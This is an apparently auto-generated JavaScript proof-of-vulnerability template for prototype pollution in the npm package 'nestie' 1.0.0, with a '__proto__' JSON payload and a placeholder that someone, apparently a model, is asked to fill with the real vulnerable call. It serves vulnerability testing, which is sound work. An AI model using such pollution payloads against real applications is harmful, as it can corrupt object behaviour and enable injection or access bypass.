// Auto-generated PoV skeleton for nestie_1.0.0 (CWE-1321)
// Package: nestie
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key '__proto__'
const target = require('nestie');

// _payload is pre-built for the '__proto__' attack vector.
// JSON.parse forces __proto__ to stay as an own property
const _target = {};
const _payload = JSON.parse('{"__proto__": {"_dt_a1214a09": true}}') ;

// {{TRIGGER_CALL}}: replace this comment with the statement(s) that invoke the
// package's REAL vulnerable API so that Object.prototype['_dt_a1214a09'] becomes true.
// Use the exact export name and FULL call signature of the vulnerable function shown
// in the patch context above. Do NOT assume a 2-argument shallow call: many merge /
// assign / unflatten utilities only reach the nested object in a recursive ("deep")
// mode, which can require an extra argument or a specific argument order/form. Match
// the function's actual signature rather than a generic (_target, _payload) guess.
// DO NOT change _payload or the if() check below.
try {
{{TRIGGER_CALL}}
} catch (e) {}

if (({})._dt_a1214a09 === true) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}
